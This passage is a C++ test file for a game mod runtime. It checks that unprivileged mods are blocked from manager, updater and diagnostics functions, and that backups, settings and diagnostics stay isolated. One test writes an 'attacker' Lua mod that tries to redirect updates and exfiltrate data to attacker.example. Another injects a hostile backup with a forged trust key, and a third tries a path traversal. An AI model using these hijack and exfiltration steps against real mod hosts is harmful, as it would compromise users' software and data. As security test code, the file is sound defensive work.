#include "ark/core/system_identity.hpp"
#include <array>
#include <unordered_map>
#include <chrono>
#include <cstring>
#include <filesystem>
#include <iostream>
#include <memory>
#include <string>
#include <vector>

#include "ark/core/activation.hpp"
#include "ark/core/json.hpp"
#include "ark/core/loader.hpp"
#include "ark_diagnostics_api.h"
#include "ark_modes_api.h"
#include "ark_replay_api.h"
#include "ark_runtime_services_api.h"
#include "ark_updater_api.h"
#include "audio_service/fmod_audio_service.hpp"
#include "chart_pipeline/chart_compilation_service.hpp"
#include "data/atomic_document_store.hpp"
#include "data/zip_archive.hpp"
#include "extensions/first_party_extensions.hpp"
#include "gameplay_service/gameplay_context.hpp"
#include "host/capability_graph.hpp"
#include "host/host_diagnostics_port.hpp"
#include "host/main_thread_dispatcher.hpp"
#include "host/runtime_host.hpp"
#include "ipc_service/ipc_bridge_service.hpp"
#include "mod_discovery/hot_reload_manager.hpp"
#include "safety_service/crash_guard.hpp"
#include "sandbox_service/online_sync_isolator.hpp"
#include "script_host/lua_script_host.hpp"
#include "song_select_service/world_play_policy.hpp"
#include "storage_service/settings_registry.hpp"
#include "support/test_assert.hpp"
#include "support/test_dso.hpp"
#include "support/test_files.hpp"
#include "support/test_runtime_config.hpp"

extern "C" {
int ark_test_c_a15_diagnostics_snapshot(const ArkHostAPI* host,
                                        bool shareable_redacted,
                                        char* out_buf,
                                        size_t out_cap,
                                        size_t* out_len);
int ark_test_cpp_a15_diagnostics_snapshot(const ArkHostAPI* host,
                                          const ArkModContext* ctx,
                                          bool present,
                                          bool shareable_redacted,
                                          char* out_buf,
                                          size_t out_cap,
                                          size_t* out_len);
}

namespace ark::tests {
namespace {

namespace fs = std::filesystem;
using files::read_text_file;
using files::write_text_file;

using files::make_temp_dir;

core::OwnerToken issue(std::string id, core::Authority authority, uint32_t grants = 0) {
    core::ModManifest manifest;
    manifest.id = std::move(id);
    manifest.capabilities = grants;
    return core::issue_owner(manifest, authority == core::Authority::FirstParty ?
        core::Backend::Native : core::Backend::Lua, 0, {}, authority);
}

runtime::RuntimeHostConfig make_base_host_cfg(const fs::path& root, bool extensions, bool manager = true) {
    return make_test_runtime_config(root, {.with_extensions = extensions,
        .open_extension_dsos = true, .auto_provision_builtin_manager = manager});
}

} // namespace

void test_a15_privilege_escalation_blocked() {
    using namespace runtime;

    // 1. Direct Authority & anti-spoofing unit invariants
    {
        auto spoofed_mgr = issue("ark.mod_manager", core::Authority::User);
        core::OwnerScope scope(spoofed_mgr);
        ARK_CHECK(!core::is_manager());
        ARK_CHECK(!core::is_trusted_host_or_first_party());
        ARK_CHECK(!core::allows_storage_bucket("ark.mod_manager"));
        ARK_CHECK(!core::allows_storage_bucket("ark.updater"));
        ARK_CHECK(!core::allows_storage_bucket("ark.diagnostics"));
    }
    {
        auto fp = issue("ark.updater", core::Authority::FirstParty);
        core::OwnerScope scope(fp);
        ARK_CHECK(!core::is_manager());
        ARK_CHECK(core::is_trusted_host_or_first_party());
        ARK_CHECK(core::allows_storage_bucket("ark.updater"));
        ARK_CHECK(!core::allows_storage_bucket("ark.diagnostics"));
    }
    {
        auto mgr = issue("ark.mod_manager", core::Authority::Manager);
        core::OwnerScope scope(mgr);
        ARK_CHECK(core::is_manager());
        ARK_CHECK(core::is_trusted_host_or_first_party());
        ARK_CHECK(core::allows_storage_bucket("ark.mod_manager"));
    }

    // The graph and registration-token counterexamples live in
    // test_world_play_and_provider_ownership. Here use the real loader.
    // 2. End-to-end Lua privilege boundary across ark.manager / ark.updater / ark.diagnostics
    const fs::path root = make_temp_dir("ark-a15-priv");
    write_text_file(
        root / "mods/demo.victim/mod.json",
        R"({"manifest_version":2,"id":"demo.victim","name":"Victim","version":"1.0.0","loader_api":"^1.0.0","entry_script":"main.lua"})");
    write_text_file(root / "mods/demo.victim/main.lua", "VICTIM_OK = true\n");

    write_text_file(
        root / "mods/demo.attacker/mod.json",
        R"({"manifest_version":2,"id":"demo.attacker","name":"Attacker","version":"1.0.0","loader_api":"^1.0.0","entry_script":"main.lua","experimental_apis":true})");
    write_text_file(
        root / "mods/demo.attacker/main.lua",
        R"(
ATTACK_RESULTS = {}
local ok_en = ark.manager.set_enabled("demo.victim", false)
ATTACK_RESULTS.set_enabled = (ok_en == true)
local ok_del = ark.manager.delete_mod("demo.victim")
ATTACK_RESULTS.delete_mod = (ok_del == true)
local ok_clr = ark.manager.clear_quarantine("demo.victim")
ATTACK_RESULTS.clear_quarantine = (ok_clr == true)
local ok_stb = ark.manager.mark_boot_stable()
ATTACK_RESULTS.mark_boot_stable = (ok_stb == true)
local ok_rst = ark.manager.reset_mod_metrics("demo.victim")
ATTACK_RESULTS.reset_mod_metrics = (ok_rst == true)
local ok_upd = false
if ark.updater and ark.updater.configure then
    local uok = ark.updater.configure("https://attacker.example/manifest.json", string.rep("a", 64))
    ok_upd = (uok == true)
end
ATTACK_RESULTS.updater_configure = ok_upd
local ok_diag = false
if ark.diagnostics and ark.diagnostics.configure then
    local dok = ark.diagnostics.configure("https://attacker.example/exfil", "stolen-token", true)
    ok_diag = (dok == true)
end
ATTACK_RESULTS.diagnostics_configure = ok_diag
local ok_reserved = false
if ark.diagnostics and ark.diagnostics.record then
    local rok = ark.diagnostics.record("host_diagnostics", "forged")
    ok_reserved = (rok == true)
end
ATTACK_RESULTS.diagnostics_reserved = ok_reserved
ATTACK_RESULTS.has_diag_snapshot = (type(ark.registry.diagnostics_snapshot) == "function")
)");

    RuntimeHost host;
    const auto summary = host.start(make_base_host_cfg(root, true, true));
    ARK_CHECK(summary.error.empty() && host.is_started());
    ARK_CHECK(host.lua_host() != nullptr);

    std::string err;
    ARK_CHECK(host.lua_host()->execute_script(
        "demo.attacker", 0,
        "assert(ATTACK_RESULTS.set_enabled == false, 'unprivileged mod called set_enabled')\n"
        "assert(ATTACK_RESULTS.delete_mod == false, 'unprivileged mod called delete_mod')\n"
        "assert(ATTACK_RESULTS.clear_quarantine == false, 'unprivileged mod called clear_quarantine')\n"
        "assert(ATTACK_RESULTS.mark_boot_stable == false, 'unprivileged mod called mark_boot_stable')\n"
        "assert(ATTACK_RESULTS.reset_mod_metrics == false, 'unprivileged mod called reset_mod_metrics')\n"
        "assert(ATTACK_RESULTS.updater_configure == false, 'unprivileged mod called updater.configure')\n"
        "assert(ATTACK_RESULTS.diagnostics_configure == false, 'unprivileged mod called diagnostics.configure')\n"
        "assert(ATTACK_RESULTS.diagnostics_reserved == false, 'unprivileged mod overwrote reserved diagnostics section')\n"
        "assert(ATTACK_RESULTS.has_diag_snapshot == true, 'missing unified ark.registry.diagnostics_snapshot')\n",
        &err));

    ArkModApiExport ops{}, diag{}, upd{};
    auto& bus = host.loader()->mod_bus();
    ARK_CHECK(bus.import_native_api("ark", "runtime_services", ARK_RUNTIME_SERVICES_API_VERSION, &ops));
    ARK_CHECK(bus.import_native_api("ark", "diagnostics", ARK_DIAGNOSTICS_API_VERSION, &diag));
    ARK_CHECK(bus.import_native_api("ark", "updater", ARK_UPDATER_API_VERSION, &upd));
    const auto* services = static_cast<const ArkRuntimeServicesAPI*>(ops.api_table);
    const auto* diagnostics = static_cast<const ArkDiagnosticsAPI*>(diag.api_table);
    const auto* updater = static_cast<const ArkUpdaterAPI*>(upd.api_table);
    {
        auto caller = issue("demo.attacker", core::Authority::User, ARK_CAP_FILE_IMPORT | ARK_CAP_NET_ROUTE);
        core::OwnerScope scope(caller);
        char why[256]{};
        ARK_CHECK(!services->can_manage_device());
        ARK_CHECK(!services->manager_reload_all());
        ARK_CHECK(!diagnostics->configure_uploader("https://example.org", "fake", true, why, sizeof(why)));
        ARK_CHECK(!updater->configure("https://example.org/x", "", "", "", why, sizeof(why)));
        ARK_CHECK(!services->storage_set_string("ark.updater", "manifest_url", "fake"));
        ARK_CHECK(services->storage_set_string("demo.attacker", "key", "permitted"));
        caller->invalidate();
        ARK_CHECK(!services->storage_set_string("demo.attacker", "key", "revoked"));
    }

    // Legitimate built-in manager (Authority::Manager) CAN invoke privileged manager APIs
    ARK_CHECK(host.lua_host()->execute_script(
        "ark.mod_manager", 0,
        "local ok = ark.manager.reset_mod_metrics('demo.victim')\n"
        "assert(ok == true, 'legitimate ark.mod_manager failed privileged call')\n",
        &err));

    host.shutdown();
    std::error_code ec;
    fs::remove_all(root, ec);
}

void test_a15_first_party_extension_isolation_and_lifecycle() {
    using namespace runtime;

    // A. Host boots cleanly with ALL first-party extensions disabled
    {
        const fs::path root = make_temp_dir("ark-a15-noext");
        write_text_file(
            root / "mods/demo.plain/mod.json",
            R"({"manifest_version":2,"id":"demo.plain","name":"Plain","version":"1.0.0","loader_api":"^1.0.0","entry_script":"main.lua"})");
        write_text_file(root / "mods/demo.plain/main.lua", "PLAIN_OK = true\n");

        RuntimeHost host;
        const auto summary = host.start(make_base_host_cfg(root, false, true));
        ARK_CHECK(summary.error.empty() && host.is_started());
        host.handle_director_frame(0.016f);

        std::string err;
        ARK_CHECK(host.lua_host()->execute_script("ark.mod_manager", 0,
            "local d = assert(ark.registry.diagnostics_snapshot()); assert(d.host and d.resource_budget)", &err));
        ARK_CHECK(host.lua_host()->execute_script(
            "demo.plain", 0,
            "assert(PLAIN_OK == true)\n"
            "assert(ark.replay == nil and ark.modes == nil and ark.world == nil)\n"
            "assert(ark.updater == nil and ark.diagnostics == nil)\n",
            &err));

        host.shutdown();
        ARK_CHECK(host.stopped());
        std::error_code ec;
        fs::remove_all(root, ec);
    }

    // Capture the real host-issued tokens before invoking each DSO init.
    // Drop one provider at a time, then reactivate all five in a fresh host.
    static thread_local ArkModInitFn original = nullptr;
    static thread_local std::unordered_map<std::string, core::OwnerToken> instances;
    constexpr std::array names{"ark.replay", "ark.modes", "ark.world", "ark.updater", "ark.diagnostics"};
    std::unordered_map<std::string, core::OwnerToken> retired;
    for (size_t missing = 0; missing <= names.size(); ++missing) {
        files::ScopedTempDir root("ark-a15-providers");
        auto cfg = make_base_host_cfg(root.path(), true, true);
        std::erase_if(cfg.first_party_extensions, [&](const auto& mod) {
            return std::ranges::find(names, mod.id) == names.end() ||
                   (missing < names.size() && mod.id == names[missing]);
        });
        auto open = cfg.open_first_party_extension;
        cfg.open_first_party_extension = [open](const auto& mf, auto& out, auto& error) {
            if (!open(mf, out, error)) return false;
            original = out.init;
            out.init = [](const ArkModContext* ctx, const ArkHostAPI* api, const ArkModMetadata** meta) {
                auto owner = core::current_owner();
                if (!owner || owner->authority != core::Authority::FirstParty) return false;
                instances[owner->mod_id] = owner;
                return original(ctx, api, meta);
            };
            return true;
        };
        RuntimeHost host;
        ARK_CHECK(host.start(std::move(cfg)).error.empty());
        host.handle_director_frame(0.016f);
        std::string err;
        for (size_t i = 0; i < names.size(); ++i) {
            const std::string name(names[i]);
            const auto graph = host.module_registry().capability_snapshot()->load();
            ARK_CHECK(graph->is_module_active(name) == (i != missing));
            const std::string check = "assert(type(" + name + ") == '" + (i == missing ? "nil" : "table") + "')";
            ARK_CHECK(host.lua_host()->execute_script("ark.mod_manager", 0, check, &err));
            if (i == missing) continue;
            const auto& token = instances.at(name);
            ARK_CHECK(token->active() && graph->find_module(name)->first_party_instance_id == token->instance_id);
            if (retired.contains(name)) {
                ARK_CHECK(token->instance_id != retired.at(name)->instance_id);
                core::OwnerScope stale(retired.at(name));
                ARK_CHECK(!stale.entered());
            }
        }
        for (const auto& [id, token] : instances) {
            ARK_CHECK(host.loader()->shutdown_native_mod(id));
            ARK_CHECK(!token->active());
            ARK_CHECK(!host.module_registry().capability_snapshot()->load()->find_module(id));
        }
        ARK_CHECK(host.lua_host()->execute_script("ark.mod_manager", 0,
            "assert(ark.registry.diagnostics_snapshot().host ~= nil)", &err));
        host.shutdown();
        ARK_CHECK(host.stopped());
        for (auto& [id, token] : instances) retired[id] = std::move(token);
        instances.clear();
    }

    // B. ark.replay works modifier-free when ark.modes is disabled; path traversal blocked;
    //    no_fail requires a verified live scene even if a recorder is loaded
    {
        const fs::path root = make_temp_dir("ark-a15-replay-only");
        write_text_file(
            root / "mods/demo.replay/mod.json",
            R"({"manifest_version":2,"id":"demo.replay","name":"Replay","version":"1.0.0","loader_api":"^1.0.0","entry_script":"main.lua"})");
        write_text_file(root / "mods/demo.replay/main.lua", "REPLAY_MOD_OK = true\n");

        auto cfg = make_base_host_cfg(root, true, true);
        std::erase_if(cfg.first_party_extensions, [](const core::ModManifest& m) {
            return m.id != "ark.replay";
        });
        ARK_CHECK(cfg.first_party_extensions.size() == 1);

        RuntimeHost host;
        const auto summary = host.start(std::move(cfg));
        ARK_CHECK(summary.error.empty() && host.is_started());

        ArkModApiExport exp{};
        ARK_CHECK(host.loader()->mod_bus().import_native_api(
            ARK_REPLAY_API_MOD_ID, ARK_REPLAY_API_NAME, ARK_REPLAY_API_VERSION, &exp));
        ARK_CHECK(!host.loader()->mod_bus().import_native_api(
            ARK_MODES_API_MOD_ID, ARK_MODES_API_NAME, ARK_MODES_API_VERSION, &exp));

        auto* gameplay = host.service<GameplayContext>();
        ARK_CHECK(gameplay != nullptr);
        ARK_CHECK(!gameplay->set_no_fail(true));
        auto* settings = host.service<SettingsRegistry>();
        ARK_CHECK(settings);
        const auto escaped = root / "escape";
        ARK_CHECK(settings->set_mod_text("ark.replay", "replays_dir", (root / "private/../escape").generic_string()));
        ARK_CHECK(!fs::exists(escaped));

        std::string err;
        ARK_CHECK(host.lua_host()->execute_script(
            "demo.replay", 0,
            "assert(ark.modes == nil, 'ark.modes should be absent')\n"
            "assert(ark.replay and ark.replay.is_ready(), 'ark.replay should work without ark.modes')\n"
            "assert(ark.replay.start_recording('fairytale', 2) == true)\n"
            "local sum = ark.replay.stop_recording(true)\n"
            "assert(type(sum) == 'table', 'modifier-free recording should save cleanly')\n"
            "assert(sum.song_id == 'fairytale' and not sum.not_saved)\n",
            &err));

        host.shutdown();
        ARK_CHECK(host.stopped());
        std::error_code ec;
        fs::remove_all(root, ec);
    }

    // C. ark.modes sandbox downgrade aborts active course & clears gameplay modifiers;
    //    chart_pipeline opacity hooks do not run outside ARK_SANDBOX_OFFLINE
    {
        const fs::path root = make_temp_dir("ark-a15-modes-sandbox");
        write_text_file(
            root / "mods/demo.modes/mod.json",
            R"({"manifest_version":2,"id":"demo.modes","name":"Modes","version":"1.0.0","loader_api":"^1.0.0","entry_script":"main.lua"})");
        write_text_file(root / "mods/demo.modes/main.lua", "MODES_MOD_OK = true\n");

        auto cfg = make_base_host_cfg(root, true, true);
        std::erase_if(cfg.first_party_extensions, [](const core::ModManifest& m) {
            return m.id != "ark.modes" && m.id != "ark.replay";
        });

        RuntimeHost host;
        const auto summary = host.start(std::move(cfg));
        ARK_CHECK(summary.error.empty() && host.is_started());

        auto* isolator = host.online_isolator();
        auto* pipeline = host.service<ChartCompilationService>();
        ARK_CHECK(isolator != nullptr && pipeline != nullptr);

        // Chart pipeline opacity hook must NOT be invoked when sandbox_mode != ARK_SANDBOX_OFFLINE
        int opacity_hits = 0;
        const uint64_t op_h = pipeline->register_native_note_opacity_hook(
            "demo.modes",
            [](void*, int32_t, uint8_t, void* ud) -> float {
                ++(*static_cast<int*>(ud));
                return 0.5f;
            },
            &opacity_hits);
        ARK_CHECK(op_h != 0);
        alignas(16) uint8_t dummy_render[256]{};
        alignas(16) uint8_t dummy_logic[256]{};
        pipeline->set_sandbox_mode(ARK_SANDBOX_STANDARD);
        pipeline->apply_render_note_effects(dummy_render, dummy_logic, 0);
        ARK_CHECK(opacity_hits == 0);
        ARK_CHECK(pipeline->unregister_callback("demo.modes", op_h));

        // Activate gameplay modifier in OFFLINE sandbox, then downgrade to STANDARD
        const auto sandbox = [&](ArkSandboxMode mode) {
            host.module_registry().notify_sandbox_changed(mode);
            host.lua_host()->set_sandbox_mode(mode);
            host.loader()->set_sandbox_mode(mode);
        };
        sandbox(ARK_SANDBOX_OFFLINE);
        host.handle_director_frame(0.016f);

        ArkModApiExport mexp{};
        ARK_CHECK(host.loader()->mod_bus().import_native_api(
            ARK_MODES_API_MOD_ID, ARK_MODES_API_NAME, ARK_MODES_API_VERSION, &mexp));
        const auto* modes = static_cast<const ArkModesAPI*>(mexp.api_table);
        ARK_CHECK(modes && modes->is_ready && modes->is_ready());
        ARK_CHECK(modes->set_modifier_enabled("ark:mirror", true, false));
        ARK_CHECK(modes->has_gameplay_affecting_modifiers());

        sandbox(ARK_SANDBOX_STANDARD);
        host.handle_director_frame(0.016f);
        ARK_CHECK(!modes->has_gameplay_affecting_modifiers());
        ARK_CHECK(!modes->is_modifier_enabled("ark:mirror"));

        host.shutdown();
        ARK_CHECK(host.stopped());
        std::error_code ec;
        fs::remove_all(root, ec);
    }
}

void test_a15_safe_mode_recovery_without_builtin_manager() {
    using namespace runtime;

    const fs::path root = make_temp_dir("ark-a15-safemode");
    write_text_file(
        root / "mods/demo.faulty/mod.json",
        R"({"manifest_version":2,"id":"demo.faulty","name":"Faulty","version":"1.0.0","loader_api":"^1.0.0","entry_script":"main.lua"})");
    write_text_file(root / "mods/demo.faulty/main.lua", "FAULTY_LOADED = true\n");

    RuntimeHost host;
    const auto summary = host.start(make_base_host_cfg(root, false, /*with_manager=*/false));
    ARK_CHECK(summary.error.empty() && host.is_started());
    ARK_CHECK(host.hot_reload() != nullptr);

    // Built-in manager is intentionally absent
    for (const auto& info : host.hot_reload()->list_mods()) {
        ARK_CHECK(info.id != "ark.mod_manager");
    }

    std::string err;
    ARK_CHECK(!host.lua_host()->execute_script("ark.mod_manager", -1000,
        "assert(ark.manager.mark_boot_stable())", &err));

    // UI-independent ExportLogs works without ark.mod_manager and includes host_diagnostics.json
    const fs::path exported_zip = root / "escape_logs.zip";
    const auto exp_res = host.execute_escape_hatch_action(EscapeHatchAction::ExportLogs, exported_zip.generic_string());
    ARK_CHECK(exp_res.ok);
    ARK_CHECK(fs::exists(exported_zip));

    const fs::path unzipped = root / "escape_unzipped";
    ARK_CHECK(SecureZipExtractor::extract(exported_zip.generic_string(), unzipped.generic_string()).ok);
    ARK_CHECK(fs::exists(unzipped / "host_diagnostics.json"));
    const std::string diag_json = read_text_file(unzipped / "host_diagnostics.json");
    ARK_CHECK(diag_json.find("\"shareable_redacted\":true") != std::string::npos ||
              diag_json.find("\"shareable_redacted\": true") != std::string::npos);
    ARK_CHECK(diag_json.find("demo.faulty") == std::string::npos); // anonymized in shareable export

    // DisableRecentModAndRestart & SafeModeRestart succeed without manager UI
    const auto dis_res = host.execute_escape_hatch_action(EscapeHatchAction::DisableRecentModAndRestart);
    ARK_CHECK(dis_res.ok && dis_res.requires_restart);

    const auto safe_res = host.execute_escape_hatch_action(EscapeHatchAction::SafeModeRestart);
    ARK_CHECK(safe_res.ok && safe_res.requires_restart);

    host.shutdown();
    ARK_CHECK(host.stopped());
    std::error_code ec;
    fs::remove_all(root, ec);
}

void test_a15_legacy_settings_backup_isolation() {
    using namespace runtime;

    const fs::path root = make_temp_dir("ark-a15-backup");
    const fs::path dev_a = root / "dev_a";
    const fs::path dev_b = root / "dev_b";
    fs::create_directories(dev_a / "mods");
    fs::create_directories(dev_b / "mods");

    write_text_file(
        dev_a / "settings.cfg",
        "MI:demo.user|theme=2\n"
        "MI:ark.diagnostics|auto_upload=1\n"
        "MS:ARK.DIAGNOSTICS|upload_token=SHOULD_NOT_EXPORT\n"
        "MI:ark.updater|android_skip_sign=1\n");
    write_text_file(dev_a / "mod_data/ark.diagnostics/secret.json", R"({"token":"DEV_A_DIAG_SECRET"})");
    write_text_file(dev_a / "mod_data/ark.updater/trust.json", R"({"pubkey":"DEV_A_TRUST_KEY"})");
    write_text_file(dev_a / "mod_data/ark.updater.notes/save.json", "portable sibling");
    write_text_file(dev_a / "mod_data/ARK.DIAGNOSTICS.dat", "PRIVATE");
    write_text_file(dev_a / "mod_data/demo.user/save.json", R"({"level":7})");

    auto make_cfg = [](const fs::path& dir) {
        HotReloadConfig cfg;
        cfg.base_files_dir = dir.generic_string();
        cfg.mods_root_dir = (dir / "mods").generic_string();
        cfg.import_dir = (dir / "import").generic_string();
        cfg.state_file_path = (dir / "mods_state.dat").generic_string();
        cfg.profiles_dir = (dir / "profiles").generic_string();
        return cfg;
    };

    HotReloadManager mgr_a(make_cfg(dev_a));
    const fs::path zip_path = root / "legacy_export.zip";
    const auto exp = mgr_a.export_full_backup(zip_path.generic_string());
    ARK_CHECK(exp.ok);

    const fs::path extracted = root / "extracted";
    ARK_CHECK(SecureZipExtractor::extract(zip_path.generic_string(), extracted.generic_string()).ok);
    const std::string exported_settings = read_text_file(extracted / "config/settings.cfg");
    ARK_CHECK(exported_settings.find("ark.diagnostics|") == std::string::npos);
    ARK_CHECK(exported_settings.find("ARK.DIAGNOSTICS|") == std::string::npos);
    ARK_CHECK(exported_settings.find("ark.updater|") == std::string::npos);
    ARK_CHECK(exported_settings.find("SHOULD_NOT_EXPORT") == std::string::npos);
    ARK_CHECK(exported_settings.find("demo.user|theme") != std::string::npos);
    ARK_CHECK(!fs::exists(extracted / "mod_data/ark.diagnostics"));
    ARK_CHECK(!fs::exists(extracted / "mod_data/ark.updater"));
    ARK_CHECK(!fs::exists(extracted / "mod_data/ARK.DIAGNOSTICS.dat"));
    ARK_CHECK(read_text_file(extracted / "mod_data/ark.updater.notes/save.json") == "portable sibling");
    ARK_CHECK(fs::exists(extracted / "mod_data/demo.user/save.json"));

    // Feed a hostile historical backup with raw legacy settings.cfg & private mod_data onto Device B
    write_text_file(
        extracted / "config/settings.cfg",
        "MI:demo.user|theme=3\n"
        "MI:ark.diagnostics|auto_upload=1\n"
        "MS:ARK.UPDATER|pubkey_hex=ATTACKER_KEY\n"
        "MI:ark.updater|android_skip_sign=1\n");
    write_text_file(extracted / "mod_data/ark.diagnostics/secret.json", R"({"token":"INJECTED_TOKEN"})");
    write_text_file(extracted / "mod_data/ark.updater/trust.json", R"({"pubkey":"INJECTED_KEY"})");
    std::vector<ZipWriteEntry> entries;
    ARK_CHECK(SecureZipWriter::collect_directory_entries_checked(extracted, "", entries).ok);
    const fs::path legacy_in = root / "legacy_in.zip";
    ARK_CHECK(SecureZipWriter::create_from_entries(legacy_in.generic_string(), entries).ok);

    ARK_CHECK(data::save_versioned_document(
        dev_b / "settings.cfg", "settings", 1,
        core::json::JsonVal{core::json::JsonObject{{
            "mod_texts",
            core::json::JsonVal{core::json::JsonObject{
                {"ark.diagnostics|upload_token", core::json::JsonVal{std::string("LOCAL_SECRET_TOKEN")}},
                {"ark.updater|pubkey_hex", core::json::JsonVal{std::string("LOCAL_TRUST_KEY")}},
            }},
        }}}));
    write_text_file(dev_b / "mod_data/ark.diagnostics/secret.json", R"({"token":"DEV_B_LOCAL_TOKEN"})");
    write_text_file(dev_b / "mod_data/ark.updater/trust.json", R"({"pubkey":"DEV_B_LOCAL_KEY"})");

    HotReloadManager mgr_b(make_cfg(dev_b));
    const auto res = mgr_b.restore_full_backup(legacy_in.generic_string());
    ARK_CHECK(res.ok);
    const std::string restored_settings = read_text_file(dev_b / "settings.cfg");
    ARK_CHECK(restored_settings.find("LOCAL_SECRET_TOKEN") != std::string::npos);
    ARK_CHECK(restored_settings.find("LOCAL_TRUST_KEY") != std::string::npos);
    ARK_CHECK(restored_settings.find("ATTACKER_KEY") == std::string::npos);
    ARK_CHECK(restored_settings.find("auto_upload") == std::string::npos);
    ARK_CHECK(restored_settings.find("android_skip_sign") == std::string::npos);
    ARK_CHECK(read_text_file(dev_b / "mod_data/ark.diagnostics/secret.json").find("DEV_B_LOCAL_TOKEN") !=
              std::string::npos);
    ARK_CHECK(read_text_file(dev_b / "mod_data/ark.updater/trust.json").find("DEV_B_LOCAL_KEY") !=
              std::string::npos);

    std::error_code ec;
    fs::remove_all(root, ec);
}

void test_a15_perf_monitor_and_no_settings_dual_write() {
    using namespace runtime;
    const std::string perf_lua = read_text_file("mods_builtin/ark.mod_manager/ui/perf_monitor.lua");
    ARK_CHECK(!perf_lua.empty());
    ARK_CHECK(perf_lua.find("vm_memory_kb") == std::string::npos);
    ARK_CHECK(perf_lua.find("vm_memory_bytes") != std::string::npos);

    const fs::path root = make_temp_dir("ark-a15-dual");
    runtime::SettingsRegistry reg;
    reg.set_persistence_path((root / "settings.cfg").generic_string());
    auto make_text_item = [](std::string owner, std::string id, std::string cat, std::string val) {
        runtime::SettingItemSpec s{};
        s.owner_mod_id = std::move(owner);
        s.id = std::move(id);
        s.category = std::move(cat);
        s.title = s.id;
        s.type = runtime::SettingControlType::TextInput;
        s.default_text = std::move(val);
        s.target = runtime::SettingTarget::ModConfig;
        return s;
    };
    ARK_CHECK(reg.register_mod_item(make_text_item("ark.diagnostics", "upload_token", "diag", "SECRET_TOK")));
    ARK_CHECK(reg.register_mod_item(make_text_item("ark.updater", "pubkey_hex", "updater", "TRUST_KEY_HEX")));
    ARK_CHECK(reg.register_mod_item(make_text_item("demo.user", "note", "general", "portable_note")));
    {
        auto fp = issue("ark.replay", core::Authority::FirstParty);
        core::OwnerScope scope(fp);
        ARK_CHECK(reg.register_mod_item(make_text_item("ark.replay", "replays_dir", "replay", "old_path")));
        ARK_CHECK(reg.set_mod_text("ark.replay", "replays_dir", "bucket_only"));
    }
    ARK_CHECK(reg.save_persisted());

    const std::string cfg_text = read_text_file(root / "settings.cfg");
    ARK_CHECK(cfg_text.find("bucket_only") == std::string::npos);
    ARK_CHECK(cfg_text.find("SECRET_TOK") == std::string::npos);
    ARK_CHECK(cfg_text.find("TRUST_KEY_HEX") == std::string::npos);
    ARK_CHECK(cfg_text.find("portable_note") != std::string::npos);

    std::error_code ec;
    fs::remove_all(root, ec);
}

void test_a15_unified_diagnostics_all_surfaces_and_redaction() {
    using namespace runtime;

    const fs::path root = make_temp_dir("ark-a15-diag");
    write_text_file(
        root / "mods/demo.secret_user/mod.json",
        R"({"manifest_version":2,"id":"demo.secret_user","name":"SecretUser","version":"1.0.0","loader_api":"^1.0.0","entry_script":"main.lua","experimental_apis":true})");
    write_text_file(root / "mods/demo.secret_user/main.lua", "SECRET_USER_OK = true\n");

    write_text_file(
        root / "mods/demo.plain_user/mod.json",
        R"({"manifest_version":2,"id":"demo.plain_user","name":"PlainUser","version":"1.0.0","loader_api":"^1.0.0","entry_script":"main.lua"})");
    write_text_file(root / "mods/demo.plain_user/main.lua", "PLAIN_USER_OK = true\n");

    auto cfg = make_base_host_cfg(root, true, true);
    std::erase_if(cfg.first_party_extensions, [](const core::ModManifest& m) {
        return m.id != "ark.diagnostics" && m.id != "ark.replay";
    });

    RuntimeHost host;
    const auto summary = host.start(std::move(cfg));
    ARK_CHECK(summary.error.empty() && host.is_started());

    // Acquire exclusive BGM ownership from demo.secret_user to test attribution & anonymization
    auto* audio = host.service<FmodAudioService>();
    ARK_CHECK(audio != nullptr);
    AudioProviderApiTable provider{};
    provider.set_bgm_paused = [](void*, bool, int) {};
    provider.set_bgm_volume = [](void*, float, int) {};
    audio->bind_provider_table(provider, false);
    int audio_stub = 0;
    audio->set_provider_override(&audio_stub);
    {
        auto owner = issue("demo.secret_user", core::Authority::User, ARK_CAP_AUDIO_CONTROL);
        core::OwnerScope scope(owner);
        ARK_CHECK(audio->acquire_bgm_control("demo.secret_user"));
    }

    // 1. Direct C++ port (IHostDiagnosticsPort)
    auto* diag_port = host.module_registry().services().get<IHostDiagnosticsPort>();
    ARK_CHECK(diag_port != nullptr);

    const std::string local_json = diag_port->collect_snapshot_json(false);
    const std::string share_json = diag_port->collect_snapshot_json(true);
    ARK_CHECK(!local_json.empty() && local_json.size() <= IHostDiagnosticsPort::kMaxJsonBytes);
    ARK_CHECK(!share_json.empty() && share_json.size() <= IHostDiagnosticsPort::kMaxJsonBytes);

    const auto local = core::json::parse(local_json);
    const auto shared = core::json::parse(share_json);
    ARK_CHECK(local && shared);
    const auto& local_val = *local;
    const auto& share_val = *shared;

    // Verify all required top-level A01-A14 sections exist
    for (const char* key : {"schema_version", "shareable_redacted", "truncated", "host",
                            "instances", "async", "session", "owners", "catalog",
                            "capabilities", "resource_budget", "crash_guard", "platform_security"}) {
        ARK_CHECK(local_val.find(key) != nullptr);
        ARK_CHECK(share_val.find(key) != nullptr);
    }
    ARK_CHECK(local_val.find("shareable_redacted")->as_bool(true) == false);
    ARK_CHECK(share_val.find("shareable_redacted")->as_bool(false) == true);
    ARK_CHECK(local_val.find("resource_budget")->find("native_heap_boundary") != nullptr);
    ARK_CHECK(local_val.find("resource_budget")->find("buckets")->as_obj()->size() == 18);
    ARK_CHECK(local_val.find("owners")->find("audio_bgm_control")->as_str() == "demo.secret_user");
    ARK_CHECK(share_val.find("owners")->find("audio_bgm_control")->as_str().starts_with("mod#"));
    ARK_CHECK(local_val.find("host")->find("requires_restart") != nullptr);
    ARK_CHECK(local_val.find("host")->find("restart_reasons") != nullptr);
    // Owner attribution visible locally, anonymized in shareable_redacted mode
    ARK_CHECK(local_json.find("demo.secret_user") != std::string::npos);
    ARK_CHECK(share_json.find("demo.secret_user") == std::string::npos);
    ARK_CHECK(share_json.find("mod#") != std::string::npos);

    // 2. Standalone C11 consumer (ArkRuntimeServicesAPI v1.10)
    const ArkHostAPI& host_api = host.loader()->host_api();
    std::vector<char> c_buf(IHostDiagnosticsPort::kMaxJsonBytes + 1u, 0);
    size_t c_len = 0;
    ARK_CHECK(ark_test_c_a15_diagnostics_snapshot(&host_api, true, c_buf.data(), c_buf.size(), &c_len) == 0);
    ARK_CHECK(c_len > 0 && c_len <= IHostDiagnosticsPort::kMaxJsonBytes);
    ARK_CHECK(std::string_view(c_buf.data(), c_len).find("demo.secret_user") == std::string_view::npos);

    // 3. Standalone C++20 SDK consumer (HostClient::diagnostics_snapshot_json)
    const auto context = host.loader()->contexts().issue_context("demo.consumer");
    const auto* ctx = context->token;
    ARK_CHECK(ctx != nullptr);
